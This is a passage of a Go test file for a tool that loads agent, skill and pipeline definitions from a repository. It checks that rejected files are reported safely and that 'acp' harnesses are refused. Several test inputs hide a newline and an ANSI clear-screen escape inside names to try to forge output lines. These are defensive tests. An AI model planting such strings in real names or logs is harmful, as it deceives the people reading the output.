			t.Run(fmt.Sprintf("%s of %q", use, letter.inPath), func(t *testing.T) {
				_, err := person.WithRepositoryFiles("default", files)
				if err == nil {
					t.Fatal("the job starts, want an error")
				}
				if use == "a file of a skill" && !strings.Contains(err.Error(), "skills/testing/") || use != "a file of a skill" && !strings.Contains(err.Error(), slices.Collect(maps.Keys(files))[0]) {
					t.Errorf("err = %.400q, want it to name the file", err)
				}
				short(t, err.Error(), letter.inPath)
			})
		}
		for _, file := range []string{"agents/" + path + ".md", "agents/" + path + ".txt", "pipelines/" + path + ".yaml", "pipelines/" + path + ".yml", "skills/" + path + "/SKILL.md", "skills/" + path} {
			t.Run(fmt.Sprintf("a file in %.8q", file), func(t *testing.T) {
				job := mustTake(t, person, "default", map[string]string{file: "SECRET"})
				mustNote(t, job, strings.SplitAfter(file, "/")[0])
				for _, note := range job.Notes {
					short(t, note, letter.inPath)
				}
			})
		}
	}
}

func TestNoNameInARepositoryForgesALineOfTheOutput(t *testing.T) {
	person := mustFromSources(t, guardedFactory())
	for name, body := range map[string]string{
		"a key":    "\"x\\nFORGED\\e[2J\": 1\n",
		"a step":   stepsOf(`{name: "x\nFORGED\e[2J", agent: plan}`),
		"an agent": stepsOf(`{name: build, agent: "x\nFORGED\e[2J"}`),
		"a skill":  stepsOf(`{name: build, agent: plan, skills: ["x\nFORGED\e[2J"]}`),
	} {
		t.Run(name, func(t *testing.T) {
			mustRefuse(t, person, "default", map[string]string{ownPipeline: body}, ownPipeline)
		})
	}
	for _, file := range []string{"agents/x\nFORGED\x1b[2J.md", "skills/x\nFORGED\x1b[2J/SKILL.md", "pipelines/x\nFORGED\x1b[2J.yaml"} {
		t.Run(strings.Split(file, "\n")[0], func(t *testing.T) {
			mustNote(t, mustTake(t, person, "default", map[string]string{file: "SECRET"}), strings.Split(file, "\n")[0])
		})
	}
}

func TestAPersonCannotMakeAcpTheHarnessOfAPipeline(t *testing.T) {
	sources := guardedFactory()
	for _, harness := range []string{"acp", "acp:goose"} {
		sources[ownPipeline] = strings.Replace(guardedPipeline, "harness: claude", "harness: "+harness, 1)
		if _, err := FromSources(sources); err == nil || !strings.Contains(err.Error(), "acp") || strings.Contains(err.Error(), "unknown key") {
			t.Errorf("harness: %s at the top: err = %v, want it refused", harness, err)
		}
	}
}
